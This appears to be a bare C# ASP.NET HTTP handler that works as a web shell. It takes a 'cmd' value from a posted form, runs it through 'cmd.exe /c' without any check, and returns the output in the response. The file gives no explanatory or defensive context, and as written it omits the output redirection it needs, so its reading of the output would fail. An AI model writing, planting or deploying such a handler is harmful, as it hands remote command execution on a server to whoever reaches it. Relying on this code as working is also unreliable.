using System;
using System.Diagnostics;
using System.Web;
public class Handler : IHttpHandler {
    public bool IsReusable { get { return false; } }
    public void ProcessRequest(HttpContext context) {
        string cmd = context.Request.Form["cmd"];
        Process p = new Process();
        p.StartInfo.FileName = "cmd.exe";
        p.StartInfo.Arguments = "/c " + cmd;
        p.StartInfo.UseShellExecute = false;
        p.Start();
        context.Response.Write(p.StandardOutput.ReadToEnd());
    }
}
